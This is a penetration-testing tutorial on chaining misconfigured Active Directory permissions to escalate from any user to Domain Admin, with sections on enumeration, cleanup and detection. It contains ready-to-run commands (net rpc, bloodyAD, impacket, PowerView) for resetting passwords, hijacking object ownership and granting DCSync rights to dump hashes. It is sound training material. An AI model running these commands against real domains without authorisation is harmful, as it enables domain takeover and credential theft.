---
titulo: "Active Directory ACL abuse chains: from any user to Domain Admin"
tipo: técnica
certificacion: CPTS
area: Active Directory
fase: Escalada de privilegios
fecha: 2026-12-30
resumen: "How to chain misconfigured permissions (ACEs) in Active Directory —GenericAll, GenericWrite, ForceChangePassword, WriteOwner, WriteDACL— to pivot from user to user up to Domain Admin. What each right does, how to abuse it, enumeration, cleanup and defense."
tags: [Active Directory, ACL, Escalada de privilegios, BloodHound]
---


In Active Directory, every object (a user, a group, a computer, the domain itself) carries a **DACL**: a list of **ACEs** that say who can do what to it. When one of those ACEs is misconfigured —a support user with `GenericAll` over another account, a group with `WriteDACL` over the domain— it stops being a permission and becomes an **attack path** that no vulnerability scanner sees.

And it rarely comes alone. The usual shape is to **chain them**: you control A, A controls B, B belongs to a group with rights over C… and so on, hopping from identity to identity, all the way to Domain Admin. That is the mechanic **BloodHound** draws as edges, and the one this article walks right by right.

## Why they chain

The mental trick is simple: **every ACE you abuse gives you a new identity**, and that identity has its own permissions. You reset a user's password → now you are them → you look at what they control → you abuse the next ACE. The key is not memorizing commands but **following the thread**: start from the user you control and ask "who do I have something over?", again and again.

## The abusable ACEs, one by one

The examples use generic names: `domain.local`, the user you control `<user>` and the victim `<target>`.

**ForceChangePassword** (also granted by `GenericAll` and `AllExtendedRights`) · *reset the password without knowing the old one* → you authenticate as the victim.
```bash
# Linux
net rpc password <target> '<new>' -U domain.local/<user> -S 10.10.10.10
```
```powershell
# Windows (PowerView / AD module)
Set-DomainUserPassword -Identity <target> -AccountPassword (ConvertTo-SecureString '<new>' -AsPlainText -Force)
```
> ⚠️ Resetting is **noisy and irreversible** for the legitimate user: warn them and note it in the report.

**GenericWrite / WriteProperty(servicePrincipalName) / Validated-SPN (over a user)** · *write its SPN* → you make it kerberoastable without touching its password, request the TGS and crack it offline. This is **targeted Kerberoasting** → deep dive: [Targeted Kerberoasting (WriteSPN)](/en/blog/targeted-kerberoasting-writespn/).

**GenericWrite / GenericAll / Self / AddMember (over a group)** · *edit the membership* → you add yourself and inherit whatever the group has.
```bash
# Linux (net won't do Self-Membership; use bloodyAD/LDAP)
net rpc group addmem '<group>' <user> -U domain.local/<user> -S 10.10.10.10
bloodyAD -u <user> -p '<password>' -d domain.local --host 10.10.10.10 add groupMember '<group>' <user>
```
```powershell
Add-DomainGroupMember -Identity '<group>' -Members '<user>'
```

**WriteOwner** · *become the object's owner*; the owner implicitly holds `WriteDacl`, so it is the first step to rewriting its DACL.
```bash
impacket-owneredit -action write -new-owner <user> -target <target> -dc-ip 10.10.10.10 domain.local/<user>:'<password>'
```
```powershell
Set-DomainObjectOwner -Identity <target> -OwnerIdentity <user>
```

**WriteDACL** · *write the object's own DACL* → you grant yourself any ACE. Over the **domain**, the prize is **DCSync**.
```bash
impacket-dacledit -action write -rights DCSync -principal <user> -target-dn 'DC=domain,DC=local' -dc-ip 10.10.10.10 domain.local/<user>:'<password>'
```
```powershell
Add-DomainObjectAcl -TargetIdentity $(Get-DomainSID) -PrincipalIdentity <user> -Rights DCSync
```

**GenericAll** · full control = any of the above depending on the object. Over a **computer with LAPS**, it also lets you read its local admin password (`ms-mcs-AdmPwd`).

**AllExtendedRights** · covers the extended rights: password reset, reading LAPS/gMSA and —if over the domain— the two replication rights that make up **DCSync**.

## Following the chain

Put together, a typical chain reads like this:

> `<user>` has **GenericAll** over A → reset A → A has **ForceChangePassword** over B → reset B → B is in a group with **GenericWrite** over C → set an SPN and kerberoast C → C has **WriteDACL** over the domain → grant yourself **DCSync** → dump the hashes.

Two combinations that show up a lot:

- **WriteOwner → WriteDACL → GenericAll**: become owner, grant yourself full control, then abuse whatever applies.
- **Anything → DCSync**: the end of most chains is reaching an object with replication rights over the domain.

## Enumeration

- **BloodHound** is fastest: your user's node → *Node Info → Outbound Object Control*, and *Shortest Paths to Domain Admins*. Right-click each edge → **Help** gives you the abuse command and the opsec.
- **PowerView** (Windows): `Get-DomainObjectAcl -ResolveGUIDs -Identity <target> | ?{$_.SecurityIdentifier -eq <your-SID>}`; `Find-InterestingDomainAcl -ResolveGUIDs` dumps all non-standard ACEs.
- **dacledit.py** (Linux): `impacket-dacledit -action read -principal <user> -target <target> -dc-ip 10.10.10.10 domain.local/<user>:'<password>'`.

## Cleanup

Chaining ACLs leaves a trail and, sometimes, damage. When you're done:

- **Reset passwords**: they can't be "un-reset". Note them in the report so the client can restore them; it's the most disruptive change of all.
- **ACEs you granted yourself**: remove them (`dacledit -action remove`, or `-action backup`/`restore` if you saved the original DACL before touching it).
- **Added memberships**: remove yourself from the groups (`Remove-DomainGroupMember` / `net rpc group delmem`).
- **Fake SPNs**: delete them (`Set-DomainObject -Clear serviceprincipalname`).

## Defense and detection

- **Least privilege on ACLs**: audit who has `GenericAll`, `WriteDACL`, `WriteOwner` or replication rights over sensitive objects (the domain, privileged groups, tier-0 accounts). Most of these chains are born from a "temporary" delegation nobody reviewed.
- **Tiering model**: a support account should have no ACE over administration accounts.
- **Events to watch**: 4724 (password reset), 4728/4732 (added to a security/local group), 5136 on `nTSecurityDescriptor` (DACL change) and 4738 / changes to `servicePrincipalName`. BloodHound can also be run **defensively** to find these paths before the attacker does.

## References

- Will Schroeder (harmj0y): [An ACE Up the Sleeve: Designing Active Directory DACL Backdoors](https://www.specterops.io/assets/resources/an_ace_up_the_sleeve.pdf).
- The Hacker Recipes: [Abuse of ACEs/ACLs](https://www.thehacker.recipes/ad/movement/dacl).
- SpecterOps: [BloodHound](https://github.com/SpecterOps/BloodHound) and its edge documentation.
- HTB Academy: [Active Directory Enumeration & Attacks](https://academy.hackthebox.com/course/preview/active-directory-enumeration--attacks) module.
